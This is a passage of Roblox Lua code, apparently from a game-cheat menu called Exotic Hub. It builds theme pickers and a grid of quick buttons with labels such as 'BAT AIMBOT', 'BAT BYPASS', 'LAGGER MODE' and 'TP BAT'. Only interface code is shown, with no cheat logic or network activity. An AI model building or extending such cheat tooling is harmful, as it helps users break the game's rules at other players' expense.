			"AUTO LEFT", "AUTO RIGHT", "TP BAT", "BAT AIMBOT", "DROP", "TP DOWN",
			"LAGGER MODE", "BAT BYPASS", "INSTA RESET", "CARRY MODE",
			"AUTO PLAY", "CUSTOM SPEED",
		}
		if type(_G.__ExoticHiddenQuickButtons) ~= "table" then
			_G.__ExoticHiddenQuickButtons = {}
		end
		local panel = Instance.new("Frame")
		panel.Name = "QuickButtonsVisibilityPanel"
		panel.Size = UDim2.new(1, 0, 0, 8 + #BTN_LABELS * 28)
		panel.BackgroundColor3 = Color3.fromRGB(16, 14, 24)
		panel.BackgroundTransparency = 0.2
		panel.BorderSizePixel = 0
		panel.LayoutOrder = 50
		panel.Parent = visualSection
		Instance.new("UICorner", panel).CornerRadius = UDim.new(0, 10)
		local title = Instance.new("TextLabel", panel)
		title.Size = UDim2.new(1, -12, 0, 22)
		title.Position = UDim2.new(0, 6, 0, 2)
		title.BackgroundTransparency = 1
		title.Font = Enum.Font.FredokaOne
		title.TextSize = 11
		title.TextXAlignment = Enum.TextXAlignment.Left
		title.TextColor3 = Color3.fromRGB(230, 225, 245)
		title.Text = "BUTTONS (TOGGLE ON / OFF)"
		local function refreshRow(rowBtn, label)
			local hidden = _G.__ExoticHiddenQuickButtons[label] == true
			if _G.__ExoticHiddenQuickButtons[label] == nil and (label == "AUTO PLAY" or label == "CUSTOM SPEED") then
				hidden = true
			end
			rowBtn.Text = (hidden and "OFF  " or "ON   ") .. label
			rowBtn.BackgroundColor3 = hidden and Color3.fromRGB(42, 34, 52) or Color3.fromRGB(70, 120, 210)
			rowBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
		end
		for i, label in ipairs(BTN_LABELS) do
			local row = Instance.new("TextButton", panel)
			row.Name = "HideBtn_" .. label:gsub("%s+", "")
			row.Size = UDim2.new(1, -12, 0, 24)
			row.Position = UDim2.new(0, 6, 0, 24 + (i - 1) * 28)
			row.BackgroundColor3 = Color3.fromRGB(70, 120, 210)
			row.BorderSizePixel = 0
			row.AutoButtonColor = false
			row.Font = Enum.Font.FredokaOne
			row.TextSize = 11
			row.TextXAlignment = Enum.TextXAlignment.Left
			Instance.new("UICorner", row).CornerRadius = UDim.new(0, 7)
			refreshRow(row, label)
			row.MouseButton1Click:Connect(function()
				local hidden = _G.__ExoticHiddenQuickButtons
				local currentlyHidden = hidden[label] == true
				if hidden[label] == nil and (label == "AUTO PLAY" or label == "CUSTOM SPEED") then
					currentlyHidden = true
				end
				if currentlyHidden then
					hidden[label] = false  -- force show
				else
					hidden[label] = true   -- hide
				end
				if hidden[label] == false then
				end
				refreshRow(row, label)
				pcall(saveConfig)
				if type(_G.__ExoticRefreshQuickButtonTheme) == "function" then
					pcall(_G.__ExoticRefreshQuickButtonTheme)
				end
			end)
		end
	end
	makeToggleNoKeybind(visualSection, "Lock Buttons", "Lock Buttons")
	do
	local mainThemesBtnContainer = Instance.new("Frame", visualSection)
	mainThemesBtnContainer.Name = "MainThemesBtnContainer"
	mainThemesBtnContainer.Visible = true
	mainThemesBtnContainer.Size = UDim2.new(1, 0, 0, 30)
	mainThemesBtnContainer.BackgroundTransparency = 1
	mainThemesBtnContainer.BorderSizePixel = 0
	mainThemesBtnContainer.ZIndex = 12
	mainThemesBtnContainer.LayoutOrder = 20
	local mainThemesBtn = Instance.new("TextButton", mainThemesBtnContainer)
	mainThemesBtn.Name = "MainThemesBtn"
	mainThemesBtn.AnchorPoint = Vector2.new(0.5, 0)
	mainThemesBtn.Size = UDim2.new(0, 150, 0, 30)
	mainThemesBtn.Position = UDim2.new(0.5, 0, 0, 0)
	mainThemesBtn.BackgroundColor3 = Color3.fromRGB(30,30,38)
	mainThemesBtn.BackgroundTransparency = 0.12
	mainThemesBtn.AutoButtonColor = false
	mainThemesBtn.Font = Enum.Font.FredokaOne
	mainThemesBtn.Text = "Colors"
	mainThemesBtn.TextColor3 = Color3.fromRGB(235,240,245)
	mainThemesBtn.TextSize = 11
	mainThemesBtn.ZIndex = 12
	mainThemesBtn.TextXAlignment = Enum.TextXAlignment.Center
	mainThemesBtn.TextYAlignment = Enum.TextYAlignment.Center
	Instance.new("UICorner", mainThemesBtn).CornerRadius = UDim.new(0, 8)
	local mainThemesBtnStroke = Instance.new("UIStroke", mainThemesBtn)
	mainThemesBtnStroke.Color = Color3.fromRGB(255,255,255)
	mainThemesBtnStroke.Thickness = 1.2
	mainThemesBtnStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	mainThemesBtnStroke.Transparency = 0.15
	local mainThemesFrame = Instance.new("Frame")
	mainThemesFrame.Name = "MainThemesPanel"
	mainThemesFrame.Size = UDim2.fromOffset(260, 268)
	mainThemesFrame.BackgroundColor3 = Color3.fromRGB(48, 92, 138)
	mainThemesFrame.BorderSizePixel = 0
	mainThemesFrame.Visible = false
	mainThemesFrame.ZIndex = 20
	mainThemesFrame.Parent = ScreenGui
	local themesGradient = Instance.new("UIGradient", mainThemesFrame)
	themesGradient.Color = ColorSequence.new({
	ColorSequenceKeypoint.new(0, Color3.fromRGB(38, 75, 118)),
	ColorSequenceKeypoint.new(0.48, Color3.fromRGB(67, 120, 174)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(34, 67, 108)),
	})
	themesGradient.Rotation = 35
	local function positionMainThemesPanel()
	if Panel then
	local panelX = Panel.Position.X.Offset + Panel.Size.X.Offset
	mainThemesFrame.Position = UDim2.new(
	Panel.Position.X.Scale,
	panelX + 24,
	Panel.Position.Y.Scale,
	Panel.Position.Y.Offset + 6
	)
	end
	end
	if Panel then
	Panel:GetPropertyChangedSignal("Position"):Connect(function()
	if _G.__ExoticModernGuiActive or not mainThemesFrame.Parent then return end
	if mainThemesFrame.Visible then positionMainThemesPanel() end
	end)
	Panel:GetPropertyChangedSignal("Size"):Connect(function()
	if _G.__ExoticModernGuiActive or not mainThemesFrame.Parent then return end
	if mainThemesFrame.Visible then positionMainThemesPanel() end
	end)
	local mainThemesWasOpen = false
	Panel:GetPropertyChangedSignal("Visible"):Connect(function()
	if _G.__ExoticModernGuiActive or not mainThemesFrame.Parent then return end
	if not Panel.Visible then
	if mainThemesFrame.Visible then
	mainThemesWasOpen = true
	mainThemesFrame.Visible = false
	else
	mainThemesWasOpen = false
	end
	else
	if mainThemesWasOpen then
	positionMainThemesPanel()
	mainThemesFrame.Visible = true
	end
	end
	end)
	end
	Instance.new("UICorner", mainThemesFrame).CornerRadius = UDim.new(0, 12)
	local themesStroke = Instance.new("UIStroke", mainThemesFrame)
	themesStroke.Color = Color3.fromRGB(0, 0, 0)
	themesStroke.Thickness = 0
	themesStroke.Transparency = 1
	local pendingBackground = bgIndex or 1
	local themeCards = {}
	local function refreshMainThemeCards()
	for index, data in ipairs(themeCards) do
	local selected = index == pendingBackground
	local card = data.card
	local image = data.image
	local stroke = data.stroke
	local baseX, baseY = data.baseX, data.baseY
	local baseW, baseH = data.baseW, data.baseH
	stroke.Color = Color3.fromRGB(255, 255, 255)
	stroke.Thickness = selected and 2 or 1.5
	stroke.Transparency = selected and 0.25 or 0.7
	stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	card.Size = selected and UDim2.fromOffset(math.max(4, baseW - 6), math.max(4, baseH - 6)) or UDim2.fromOffset(baseW, baseH)
	card.Position = selected and UDim2.new(0, baseX + 3, 0, baseY + 3) or UDim2.new(0, baseX, 0, baseY)
	card.BackgroundTransparency = 1
	image.Size = UDim2.new(1, 0, 1, 0)
	image.Position = UDim2.new(0, 0, 0, 0)
	image.BackgroundTransparency = 1
	end
	end
	local function layoutMainThemeCards()
	if not mainThemesFrame or not themeCards then return end
	local frameW = mainThemesFrame.AbsoluteSize.X > 0 and mainThemesFrame.AbsoluteSize.X or mainThemesFrame.Size.X.Offset
	local frameH = mainThemesFrame.AbsoluteSize.Y > 0 and mainThemesFrame.AbsoluteSize.Y or mainThemesFrame.Size.Y.Offset
	local paddingX = 12
	local paddingY = 12
	local gapX = 10
	local gapY = 10
	local safeBottom = 36
	local usableW = math.max(0, frameW - paddingX * 2)
	local usableH = math.max(0, frameH - safeBottom - paddingY * 2)
	local cardW = math.floor((usableW - gapX) / 2)
	local cardH = math.floor((usableH - gapY) / 2)
	for index, data in ipairs(themeCards) do
	local col = ((index - 1) % 2)
	local row = math.floor((index - 1) / 2)
	local x = paddingX + col * (cardW + gapX)
	local y = paddingY + row * (cardH + gapY)
	data.baseX = x
	data.baseY = y
	data.baseW = cardW
	data.baseH = cardH
	data.card.Size = UDim2.fromOffset(cardW, cardH)
	data.card.Position = UDim2.new(0, x, 0, y)
	data.image.Size = UDim2.new(1, 0, 1, 0)
	data.image.Position = UDim2.new(0, 0, 0, 0)
	end
	end
	for index, imageId in ipairs(backgroundIds) do
	local card = Instance.new("TextButton", mainThemesFrame)
	card.BackgroundColor3 = Color3.fromRGB(30,30,38)
	card.BackgroundTransparency = 1
	card.BorderSizePixel = 0
	card.Text = ""
	card.AutoButtonColor = false
	card.ZIndex = 21
	Instance.new("UICorner", card).CornerRadius = UDim.new(0, 7)
	local cardImage = Instance.new("ImageLabel", card)
	cardImage.BackgroundTransparency = 1
	cardImage.Image = imageId
	cardImage.ScaleType = Enum.ScaleType.Crop
	cardImage.ZIndex = 21
	Instance.new("UICorner", cardImage).CornerRadius = UDim.new(0, 7)
	local cardLabel = Instance.new("TextLabel", card)
	cardLabel.Size = UDim2.new(1, -12, 0, 12)
	cardLabel.Position = UDim2.new(0, 6, 1, -14)
	cardLabel.BackgroundTransparency = 1
	cardLabel.Text = "BG " .. tostring(index)
	cardLabel.TextColor3 = Color3.fromRGB(235,240,245)
	cardLabel.TextSize = 8
	cardLabel.Font = Enum.Font.FredokaOne
	cardLabel.ZIndex = 23
	cardLabel.TextStrokeColor3 = Color3.fromRGB(5, 12, 25)
	cardLabel.TextStrokeTransparency = 0.25
	local cardStroke = Instance.new("UIStroke", card)
	cardStroke.Color = Color3.fromRGB(255,255,255)
	cardStroke.Thickness = 0
	cardStroke.Transparency = 1
	cardStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	table.insert(themeCards, {
	card = card,
	image = cardImage,
	stroke = cardStroke,
	baseX = 0,
	baseY = 0,
	baseW = 0,
	baseH = 0,
	})
	card.Activated:Connect(function()
	pendingBackground = index
	refreshMainThemeCards()
	end)
	end
	local saveThemeButton = Instance.new("TextButton", mainThemesFrame)
	saveThemeButton.Size = UDim2.new(1, -24, 0, 28)
	saveThemeButton.Position = UDim2.new(0, 12, 1, -44)
	pcall(function() layoutMainThemeCards() end)
	mainThemesFrame:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
	pcall(layoutMainThemeCards)
	end)
	saveThemeButton.BackgroundColor3 = Color3.fromRGB(120,180,240)
	saveThemeButton.BorderSizePixel = 0
	saveThemeButton.Text = "Apply Color"
	saveThemeButton.TextColor3 = Color3.fromRGB(235,240,245)
	saveThemeButton.TextSize = 11
	saveThemeButton.Font = Enum.Font.FredokaOne
	saveThemeButton.ZIndex = 21
	Instance.new("UICorner", saveThemeButton).CornerRadius = UDim.new(0, 7)
	saveThemeButton.Activated:Connect(function()
	bgIndex = pendingBackground
	_G["_ExoticHub_UI_BgPicked"] = true
	if BgImage then BgImage.Image = backgroundIds[bgIndex] end
	mainThemesFrame.Visible = false
	if HeaderBgBtn then pcall(function() HeaderBgBtn.Text = tostring(bgIndex) .. "/" .. tostring(#backgroundIds) end) end
	_G["_ExoticHub_UI_BgIndex"] = bgIndex
	if _G.__ExoticApplyCurtVisualTheme then pcall(_G.__ExoticApplyCurtVisualTheme, bgIndex) end
	saveConfig()
	end)
	mainThemesBtn.Activated:Connect(function()
	pendingBackground = bgIndex
	positionMainThemesPanel()
	mainThemesFrame.Visible = not mainThemesFrame.Visible
	refreshMainThemeCards()
	end)
	if HeaderBgBtn then pcall(function() HeaderBgBtn.Visible = false end) end
	end
	;(function()
	local oldQuickButtons = _G.__ExoticQuickButtonsFrame
	if oldQuickButtons then pcall(function() oldQuickButtons:Destroy() end) end
	local quickButtons = Instance.new("Frame")
	quickButtons.Name = "ExoticQuickButtons"
	quickButtons.Size = UDim2.new(1, 0, 1, 0)
	quickButtons.Position = UDim2.new(0, 0, 0, 0)
	quickButtons.BackgroundTransparency = 1
	quickButtons.BorderSizePixel = 0
	quickButtons.Active = false
	quickButtons.ZIndex = 750
	quickButtons.Visible = toggleStates["Show Buttons"] == true
	quickButtons.Parent = ScreenGui
	_G.__ExoticQuickButtonsFrame = quickButtons
	local function quickAccent()
	if _G.__ExoticHalloweenMode == true or toggleStates["Halloween Mode"] == true then
	return Color3.fromRGB(255, 126, 26)
	end
	return _G.__ExoticAccentColor()
	end
	local function quickBase()
	if _G.__ExoticRealMobile then
		return Color3.fromRGB(18, 16, 28)  -- dark navy like the screenshot
	end
	local ok, ac = pcall(quickAccent)
	if not ok or typeof(ac) ~= "Color3" then ac = Color3.fromRGB(70, 110, 190) end
	return ac:Lerp(Color3.fromRGB(14, 20, 34), 0.8)
	end
	local function quickBorder()
	if _G.__ExoticRealMobile then
		return Color3.fromRGB(70, 72, 92)  -- soft light edge
	end
	return quickBase():Lerp(Color3.fromRGB(255, 255, 255), 0.3)
	end
	local function quickOutlineLook(pressed)
	local halloween = _G.__ExoticHalloweenMode == true or toggleStates["Halloween Mode"] == true
	if halloween then
	return Color3.fromRGB(255, 126, 26), (pressed and 8 or 6)
	end
	return Color3.fromRGB(0, 140, 255), 4
	end
	local EXOTIC_MOBILE_BUTTON_ART = {
	}
	_G.__ExoticQuickBgSets = {
		black = EXOTIC_MOBILE_BUTTON_ART,
		bw = EXOTIC_MOBILE_BUTTON_ART,
		purple = EXOTIC_MOBILE_BUTTON_ART,
		azure = EXOTIC_MOBILE_BUTTON_ART,
		blue = EXOTIC_MOBILE_BUTTON_ART,
		green = EXOTIC_MOBILE_BUTTON_ART,
		halloween = { "rbxassetid://139782488960756" },
	}
	if _G.__ExoticQuickBgIndex == nil then _G.__ExoticQuickBgIndex = 7 end
	_G.__ExoticQuickPanel = false
	local quickBgItems = {}
	local function makeQuickButton(label, order)
	local button = Instance.new("TextButton")
	button.Name = label:gsub("%s+", "") .. "Button"
	local sizeScale = Instance.new("UIScale", button)
	sizeScale.Name = "QuickButtonSizeScale"
	sizeScale.Scale = _G.__ExoticButtonsSize or 1
	local camera = workspace.CurrentCamera
	local viewX = camera and camera.ViewportSize.X or 800
	local viewY = camera and camera.ViewportSize.Y or 450
	local BTN_W = _G.__ExoticRealMobile and math.floor(math.clamp(math.floor(viewX * 0.15), 80, 110) * 0.95) or 62
	local BTN_H = _G.__ExoticRealMobile and BTN_W or 62
	local buttonGap = _G.__ExoticRealMobile and math.floor(BTN_W * 0.10) or 8
	local shape = "Rectangle"
	local isWideRect = (label == "LAGGER MODE")
	if isWideRect then
		button:SetAttribute("QuickWideRect", true)
	end
	local CORNER_R = _G.__ExoticRealMobile and 6 or 5
	local wideW = math.floor(BTN_W * 2 + buttonGap)
	if isWideRect then
		button.Size = UDim2.new(0, wideW, 0, math.floor(BTN_H * 0.85))
	else
		button.Size = UDim2.new(0, BTN_W, 0, BTN_H)
	end
	button:SetAttribute("QuickButtonShape", shape)
	local baseY = (isMobile and 62 or 71)
	local margin = isMobile and 12 or 16
	local col, row
	if order <= 10 then
		col = (order - 1) % 2
		row = math.floor((order - 1) / 2)
	else
		col = 2
		row = order - 11
	end
	local sc = _G.__ExoticButtonsSize or 1
	local fromRight = (col == 1) and 0 or ((col == 0) and 1 or 2)
	local GRID = {
		["AUTO LEFT"] = {1, 0}, ["AUTO RIGHT"] = {0, 0},
		["BAT BYPASS"] = {1, 1}, ["TP BAT"] = {0, 1},
		["BAT AIMBOT"] = {1, 2}, ["DROP"] = {0, 2},
		["TP DOWN"] = {0, 3},
		["INSTA RESET"] = {1, 4}, ["CARRY MODE"] = {0, 4},
		["LAGGER MODE"] = {0, 5},
		["CUSTOM SPEED"] = {0, 6},
	}
	local cell = GRID[label]
	if cell then
		fromRight = cell[1]
		row = cell[2]
		if isMobile or _G.__ExoticRealMobile then
			margin = math.max(8, math.floor(viewX * 0.035))
			baseY = math.max(6, math.floor(viewY * 0.035))
		else
			margin = 10
			baseY = 12
		end
	end
	if isWideRect then
		fromRight = 0
		if isMobile or _G.__ExoticRealMobile then
			margin = math.floor(viewX * 0.105)
		end
	end
	local useW = isWideRect and wideW or BTN_W
	local btnX = viewX - margin - useW * sc - fromRight * (BTN_W * sc + buttonGap)
	if isWideRect then
		btnX = viewX - margin - useW * sc
	end
	button.Position = UDim2.new(0, math.max(0, math.floor(btnX)), 0, math.floor(baseY + row * (BTN_H + buttonGap)))
	button.LayoutOrder = order
	button:SetAttribute("OriginalPosition", button.Position)
	button.BackgroundColor3 = quickBase()
	button.BackgroundTransparency = 0
	button.BorderSizePixel = 0
	button.AutoButtonColor = false
	button.Active = true
	button.Draggable = false
	button.Font = Enum.Font.FredokaOne
	button.Text = label
	if _G.__ExoticRealMobile then
		local MOBILE_TEXT = {
			["DROP"] = "DROP BR", ["BAT AIMBOT"] = "BAT AIMBOT",
			["CARRY MODE"] = "CARRY SPEED", ["LAGGER MODE"] = "LAGGER NORM",
			["BAT BYPASS"] = "BAT BYPASS",
		}
		button.Text = MOBILE_TEXT[label] or label
	end
	button.TextScaled = true
	button.TextWrapped = true
	button.TextColor3 = Color3.fromRGB(255, 255, 255)
	button.TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
	button.TextStrokeTransparency = 1
	button.Font = Enum.Font.FredokaOne
	button.ZIndex = 751
	button.Parent = quickButtons
	local btnCorner = Instance.new("UICorner")
	btnCorner.Name = "QuickShapeCorner"
	if shape == "Circle" and not isWideRect then
		btnCorner.CornerRadius = UDim.new(1, 0)
	else
		btnCorner.CornerRadius = UDim.new(0, isWideRect and 8 or CORNER_R)
	end
	btnCorner.Parent = button
	local textSizeConstraint = Instance.new("UITextSizeConstraint")
	textSizeConstraint.MinTextSize = _G.__ExoticRealMobile and 6 or 9
	textSizeConstraint.MaxTextSize = _G.__ExoticRealMobile and 10 or 13
	textSizeConstraint.Parent = button
	local textPad = Instance.new("UIPadding", button)
	textPad.PaddingLeft = UDim.new(0, 6)
	textPad.PaddingRight = UDim.new(0, 6)
	local stroke = Instance.new("UIStroke")
	stroke.Name = "QuickBlueOutline"
	stroke.Color = Color3.fromRGB(0, 140, 255)
	stroke.Thickness = 1.5
	stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	stroke.Transparency = 1
	stroke.Parent = button
	local idleBorder = Instance.new("UIStroke")
	idleBorder.Name = "QuickIdleBorder"
	idleBorder.Color = Color3.new(1, 1, 1)
	idleBorder.Thickness = 1.1
	idleBorder.Transparency = 0
	idleBorder.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	idleBorder.Parent = button
	button.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1 then
			button:SetAttribute("QPressed", true)
			local accent = Color3.fromRGB(139, 92, 246)
			pcall(function()
				if type(quickAccent) == "function" then
					local a = quickAccent()
					if typeof(a) == "Color3" then accent = a end
				end
				if type(_G.__ExoticAccentColor) == "function" then
					local a = _G.__ExoticAccentColor()
					if typeof(a) == "Color3" then accent = a end
				end
			end)
			idleBorder.Transparency = 1
			stroke.Enabled = true
			stroke.Color = Color3.fromRGB(255, 255, 255)
			stroke.Thickness = 1.6
			stroke.Transparency = 0
			stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
			if _G.__ExoticRealMobile then
				button.TextColor3 = Color3.fromRGB(255, 255, 255)
			end
		end
	end)
	button.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1 then
			button:SetAttribute("QPressed", false)
			stroke.Transparency = 1
			idleBorder.Transparency = 0
			button.BackgroundColor3 = quickBase()
			button.TextColor3 = Color3.fromRGB(255, 255, 255)
			if button:GetAttribute("QActive") == true then
				local accent = Color3.fromRGB(139, 92, 246)
				pcall(function()
					if type(quickAccent) == "function" then
						local a = quickAccent()
						if typeof(a) == "Color3" then accent = a end
					end
				end)
				stroke.Enabled = true
				stroke.Color = Color3.fromRGB(255, 255, 255)
				stroke.Thickness = 1.35
				stroke.Transparency = 0
			end
		end
	end)
	do
		local qimg = Instance.new("ImageLabel")
		qimg.Name = "QuickBgImage"
		qimg.BackgroundTransparency = 1
		qimg.Size = UDim2.new(1, 0, 1, 0)
		qimg.ScaleType = Enum.ScaleType.Crop
		qimg.ImageTransparency = 1
		qimg.ZIndex = 752
		qimg.Active = false
		qimg.Visible = false
		qimg.Image = ""
		qimg.Parent = button
		local qcorner = Instance.new("UICorner", qimg)
		qcorner.CornerRadius = UDim.new(0, CORNER_R)
		local qlbl = Instance.new("TextLabel")
		qlbl.Name = "QuickBgLabel"
		qlbl.BackgroundTransparency = 1
		qlbl.Size = UDim2.new(1, 0, 1, 0)
		qlbl.Font = Enum.Font.FredokaOne
		qlbl.TextScaled = true
		qlbl.TextWrapped = true
		qlbl.Text = button.Text
		qlbl.TextColor3 = button.TextColor3
		qlbl.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
		qlbl.TextStrokeTransparency = 0.55
		qlbl.ZIndex = 753
		qlbl.Active = false
		qlbl.Visible = false
		qlbl.Parent = button
		local qc = Instance.new("UITextSizeConstraint", qlbl)
		qc.MinTextSize = 9
		qc.MaxTextSize = 13
		local qp = Instance.new("UIPadding", qlbl)
		qp.PaddingLeft = UDim.new(0, 6)
		qp.PaddingRight = UDim.new(0, 6)
		button:GetPropertyChangedSignal("Text"):Connect(function() qlbl.Text = button.Text end)
		button:GetPropertyChangedSignal("TextColor3"):Connect(function() qlbl.TextColor3 = button.TextColor3 end)
		local function syncActive()
			qimg.ImageTransparency = (button:GetAttribute("QActive") == true) and 0.65 or 0.15
		end
		button:GetAttributeChangedSignal("QActive"):Connect(syncActive)
		quickBgItems[#quickBgItems + 1] = { button = button, img = qimg, lbl = qlbl, corner = qcorner, sync = syncActive }
	end
	do
		local FACE_OFF = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(7, 7, 9)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(34, 34, 38)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(9, 9, 11)),
		})
		local FACE_ON = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(218, 218, 224)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 255, 255)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(228, 228, 234)),
		})
		local radius = UDim.new(0, math.max(8, math.floor(BTN_W * 0.16)))
		button.BackgroundTransparency = 1
		button.TextTransparency = 1
		btnCorner.CornerRadius = radius
		for _, leftover in ipairs({ "QuickBgImage", "QuickBgLabel" }) do
			local object = button:FindFirstChild(leftover)
			if object then object.Visible = false; object:Destroy() end
		end
		local face = Instance.new("Frame")
		face.Name = "LarpFace"
		face.Size = UDim2.fromScale(1, 1)
		face.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		face.BorderSizePixel = 0
		face.Active = false
		face.ZIndex = 752
		face.Parent = button
		Instance.new("UICorner", face).CornerRadius = radius
		local faceGradient = Instance.new("UIGradient", face)
		faceGradient.Color = FACE_OFF
		local faceLabel = Instance.new("TextLabel")
		faceLabel.Name = "LarpLabel"
		faceLabel.BackgroundTransparency = 1
		faceLabel.Size = UDim2.fromScale(1, 1)
		faceLabel.Font = Enum.Font.FredokaOne
		faceLabel.TextScaled = true
		faceLabel.TextWrapped = true
		faceLabel.Text = button.Text
		faceLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
		faceLabel.Active = false
		faceLabel.ZIndex = 753
		faceLabel.Parent = button
		local faceSize = Instance.new("UITextSizeConstraint", faceLabel)
		faceSize.MinTextSize = 7
		faceSize.MaxTextSize = _G.__ExoticRealMobile and 11 or 13
		local facePad = Instance.new("UIPadding", faceLabel)
		facePad.PaddingLeft = UDim.new(0, 5)
		facePad.PaddingRight = UDim.new(0, 5)
		idleBorder.Color = Color3.new(1, 1, 1)
		idleBorder.Thickness = 1.35
		idleBorder.Transparency = 0
		local press = Instance.new("UIScale", button)
		press.Name = "LarpPressScale"
		local function syncFace()
			local on = button:GetAttribute("QActive") == true
			faceGradient.Color = on and FACE_ON or FACE_OFF
			faceLabel.TextColor3 = on and Color3.fromRGB(7, 7, 9) or Color3.fromRGB(255, 255, 255)
		end
		button:GetAttributeChangedSignal("QActive"):Connect(syncFace)
		button:GetPropertyChangedSignal("Text"):Connect(function() faceLabel.Text = button.Text end)
		button.InputBegan:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1 then
				TweenService:Create(press, TweenInfo.new(0.1, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), { Scale = 0.94 }):Play()
			end
		end)
		button.InputEnded:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.Touch or input.UserInputType == Enum.UserInputType.MouseButton1 then
				TweenService:Create(press, TweenInfo.new(0.18, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), { Scale = 1 }):Play()
			end
		end)
		syncFace()
	end
	return button, stroke
	end
	local autoLeftButton, autoLeftStroke = makeQuickButton("AUTO LEFT", 1)
	local autoRightButton, autoRightStroke = makeQuickButton("AUTO RIGHT", 2)
	local tpBatButton, tpBatStroke = makeQuickButton("TP BAT", 3)
	local aimbotButton, aimbotStroke = makeQuickButton("BAT AIMBOT", 4)
	_G.__ExoticBypassForce = false
	local bypassAimbotButton, bypassAimbotStroke = makeQuickButton("BYPASS AIMBOT", 13)
	bypassAimbotButton.Visible = false
	local dropButton, dropStroke = makeQuickButton("DROP", 5)
	local tpDownButton, tpDownStroke = makeQuickButton("TP DOWN", 6)
	local speedModeButton, speedModeStroke = makeQuickButton("LAGGER MODE", 7)
	local laggerCarryButton, laggerCarryStroke = makeQuickButton("BAT BYPASS", 8)
	local instaResetButton, instaResetStroke = makeQuickButton("INSTA RESET", 9)
	local carrySpeedButton, carrySpeedStroke = makeQuickButton("CARRY MODE", 10)
	local autoplayButton, autoplayStroke = makeQuickButton("AUTO PLAY", 12)
	autoplayButton.Visible = false
	local quickTapBlocked = {}
	quickTapBlocked.custom = {}
	quickTapBlocked.custom.button, quickTapBlocked.custom.stroke = makeQuickButton("CUSTOM SPEED", 11)
	quickTapBlocked.custom.button.Visible = false
	local quickBgKeyLast = nil
	local quickPanel = Instance.new("ImageLabel")
	quickPanel.Name = "QuickButtonsPanel"
	quickPanel.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	quickPanel.BackgroundTransparency = 0
	quickPanel.BorderSizePixel = 0
	quickPanel.Image = ""
	quickPanel.ImageTransparency = 1
	quickPanel.ZIndex = 745
	quickPanel.Active = false
	quickPanel.Visible = false
	quickPanel.Parent = quickButtons
	Instance.new("UICorner", quickPanel).CornerRadius = UDim.new(0, 22)
	local quickPanelStroke = Instance.new("UIStroke", quickPanel)
	quickPanelStroke.Thickness = 2
	quickPanelStroke.Transparency = 0.15
	quickPanelStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	local PANEL_ROWS = {
		{ autoLeftButton, autoRightButton },
		{ laggerCarryButton, tpBatButton },
		{ aimbotButton, dropButton },
		{ tpDownButton },
		{ instaResetButton, carrySpeedButton },
		{ speedModeButton },
	}
	local PANEL_OUTSIDE = { bypassAimbotButton, autoplayButton, quickTapBlocked.custom.button }
	local function layoutQuickPanelGrid()
		if _G.__ExoticQuickPanel ~= true then return end
		local sc = _G.__ExoticButtonsSize or 1
		local PANEL_SHRINK = 0.82
		local psc = sc * PANEL_SHRINK
		local gap = 10
		local cell = 62 * psc + gap
		local columns = 2
		local gridW = columns * cell - gap
		for _, r in ipairs(PANEL_ROWS) do
			for col = 1, columns do
				local b = r[col]
				local us = b and b:FindFirstChild("QuickButtonSizeScale")
				if us and us.Scale ~= psc then us.Scale = psc end
			end
		end
		local viewX = quickButtons.AbsoluteSize.X
		local viewY = quickButtons.AbsoluteSize.Y
		if viewX <= 0 or viewY <= 0 then
			local cam = workspace.CurrentCamera
			viewX = cam and cam.ViewportSize.X or 800
			viewY = cam and cam.ViewportSize.Y or 450
		end
		local origin = _G.__ExoticQuickPanelOrigin
		if not _G.__ExoticQuickPanelTopRightSet then
			origin = Vector2.new(viewX - 30 - gridW, 12)
			_G.__ExoticQuickPanelOrigin = origin
			_G.__ExoticQuickPanelTopRightSet = true
		elseif typeof(origin) ~= "Vector2" then
			origin = Vector2.new(viewX - 30 - gridW, 12)
		end
		local rowsShown = 0
		for _, r in ipairs(PANEL_ROWS) do
			local anyVisible = false
			for col = 1, columns do
				if r[col] and r[col].Visible then anyVisible = true break end
			end
			if anyVisible then rowsShown = rowsShown + 1 end
		end
		local gridH = math.max(1, rowsShown) * cell - gap
		origin = Vector2.new(
			math.clamp(origin.X, 12, math.max(12, viewX - gridW - 12)),
			math.clamp(origin.Y, 12, math.max(12, viewY - gridH - 12))
		)
		_G.__ExoticQuickPanelOrigin = origin
		local rowIndex = 0
		for _, r in ipairs(PANEL_ROWS) do
			local anyVisible = false
			for col = 1, columns do
				local b = r[col]
				if b then
					anyVisible = anyVisible or b.Visible
					local xCol = col - 1
					if #r == 1 then xCol = 0.5 end
					b.Position = UDim2.fromOffset(math.floor(origin.X + xCol * cell), math.floor(origin.Y + rowIndex * cell))
				end
			end
			if anyVisible then rowIndex = rowIndex + 1 end
		end
		if PANEL_OUTSIDE then
			local outSize = 56 * sc * 0.92
			local outGap = gap + 4
			local outX = origin.X - outSize - 10
			local outY = origin.Y + cell * 0.5
			local oi = 0
			for _, b in ipairs(PANEL_OUTSIDE) do
